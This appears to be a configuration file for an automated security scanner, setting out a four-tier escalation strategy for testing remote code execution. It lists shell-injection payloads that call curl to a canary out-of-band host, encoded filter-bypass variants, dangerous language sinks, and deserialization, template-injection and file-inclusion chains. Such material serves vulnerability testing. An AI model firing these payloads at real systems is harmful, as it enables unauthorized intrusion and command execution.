---
type: rce
max_iterations: 4
---

# RCE Refinement Strategy

## Tier 1: Canonical shell injection

```
# Metacharacter + OOB
; curl {CANARY}.interactsh.com ;
| curl {CANARY}.interactsh.com
&& curl {CANARY}.interactsh.com
|| curl {CANARY}.interactsh.com
` curl {CANARY}.interactsh.com `
$( curl {CANARY}.interactsh.com )
```

**成功条件**: oracle signal-a (OOB) or signal-b (command output)。
**次 tier トリガー**: sanitization / no OOB。

## Tier 2: Metacharacter encoding / alternative

```
# URL-encoded metachars
%3B+curl+{CANARY}
%26%26+curl+{CANARY}

# Newline injection
%0Acurl+{CANARY}
%0D%0Acurl+{CANARY}

# Null byte + extension
normal_input.txt%00; curl {CANARY} ;

# Whitespace alternative
IFS (Internal Field Separator)
curl${IFS}{CANARY}.interactsh.com

# Quote escape
'; curl {CANARY}
"; curl {CANARY}
```

**成功条件**: encoded variant で OOB / output。
**次 tier トリガー**: 全 variants で failed。

## Tier 3: Argument injection / Language runtime

対象言語/runtime に応じて:

### PHP
```
eval payload in include() / require()
system($_GET['cmd'])  (if unfiltered)
preg_replace with /e modifier
assert($_POST['code'])
```

### Python
```
eval() / exec() / os.system / subprocess.call with shell=True
pickle.loads with untrusted input (deserialization → RCE)
yaml.load (unsafe) → RCE
```

### Node.js
```
eval() / Function()
child_process.exec
Buffer.from(base64_payload).toString() → eval
```

### Java
```
Runtime.getRuntime().exec
ProcessBuilder
- Deserialization (ysoserial gadgets)
- SpEL injection (Spring)
- OGNL (Struts)
```

### Ruby
```
eval / system / backticks
YAML.load (unsafe)
Kernel.open with |command
```

## Tier 4: Deserialization / Gadget chain / Template engine chain

```
# Insecure deserialization
- Java: ysoserial で gadget 生成 → serialize → base64 → 送信
- .NET: ysoserial.net
- Python: pickle.loads(base64.b64decode("..."))
- PHP: unserialize + POP chain

# SSTI → RCE escalation
- Jinja2 / Twig / FreeMarker / Velocity chains (see ssti_refinement.md Tier 3-4)

# Prototype pollution → RCE
- __proto__.shell = "/bin/sh" etc. in Node.js apps

# LFI → RCE chain
- LFI on /var/log/apache/access.log + UA with payload → include → execute
- LFI with PHP filter chain to execute arbitrary code
```

**成功条件**: oracle confirmed with actual command execution。
**尽きたら**: refuted_with_all_tiers。

## Tier Priority Rules

- **sanitized_output (r1)** → Tier 2 (encoding) or Tier 3 (argument injection)
- **sandboxed_runtime (r2)** → refuted (RCE は成立しない範囲で escalation 不可)
- **no_oob_no_timing_no_output (r3)** → Tier 4 (deserialization / chain)
- **partial_filter_bypass (i1)** → Tier 2 (encoding variants)
- **argument_injection (i2)** → Tier 3 (language-specific)
- **deserialization_path (i3)** → Tier 4 直接
